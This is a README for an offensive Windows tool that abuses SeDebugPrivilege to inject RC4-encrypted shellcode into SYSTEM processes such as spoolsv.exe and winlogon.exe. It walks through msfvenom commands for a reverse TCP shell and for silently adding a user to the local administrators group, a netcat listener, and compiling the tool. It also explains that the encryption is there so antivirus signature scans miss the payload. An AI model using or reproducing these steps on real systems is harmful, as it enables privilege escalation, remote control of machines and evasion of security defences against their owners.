# SeDebugAbuse

Abuses `SeDebugPrivilege` to inject shellcode into a SYSTEM process. If your token has SeDebug, you can open a handle to processes you normally can't touch - and whatever runs in there runs as SYSTEM.

---

## How it works

1. Enables `SeDebugPrivilege` on the current process token
2. Opens a handle to the target SYSTEM process with `PROCESS_ALL_ACCESS`
3. Allocates RWX memory, writes shellcode, fires a remote thread

The shellcode inside the binary is RC4-encrypted (key: `PaiN05!2026`) and gets decrypted at runtime right before injection. This means the raw msfvenom shellcode never sits in the binary as plaintext - AV signature scans won't find it.

---

## Setup

### 1. Generate your shellcode

**Reverse shell:**
```
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<your-ip> LPORT=4444 -f raw -o payload.bin
```

**Add user to local admins (no callback needed):**
```
msfvenom -p windows/x64/exec CMD="net localgroup administrators paincorp\\yahiko /add" -f raw -o payload.bin
```

### 2. Encrypt it

```
python rc4.py payload.bin
```

This outputs a `BYTE sc[]` array. Paste it into `SeDebugAbuse.cpp` replacing the existing `sc[]` array, then recompile.

### 3. Start your listener

```
nc -lvnp 4444
```

---

## Compiling

**On Linux (cross-compile):**

Install MinGW if you don't have it:
```
sudo apt install mingw-w64
```

Then build:
```
make
```

Drops `SeDebugAbuse.exe` in the same folder, ready to copy over to the target.

**On Windows:**

Open the `.vcxproj` in Visual Studio and build in Release x64.

---

## Usage

```
SeDebugAbuse.exe <pid>
```

You need to be running as Administrator. SeDebugPrivilege is in the admin token by default but disabled - the tool enables it automatically before trying to open the target process.

---

## Which process to target

Not every SYSTEM process works. PID 4 (System) and lsass on newer builds are protected - OpenProcess will fail even with SeDebug. Stick to these two:

**spoolsv.exe** - Print Spooler, runs as SYSTEM, no protection. Most reliable target.
```
tasklist | findstr spoolsv
SeDebugAbuse.exe <pid>
```

**winlogon.exe** - Logon process, runs as SYSTEM, works fine on most setups.
```
tasklist | findstr winlogon
SeDebugAbuse.exe <pid>
```

Spooler is the safer bet of the two. winlogon can be session-dependent on multi-user boxes.

---

## Requirements

- Administrator on the target machine
- x64 OS, x64 shellcode
- Target process must be unprotected (no PPL)

---

## Credits

Big thanks to [xct](https://github.com/xct/SeDebugAbuse) - this project is based on his original work.
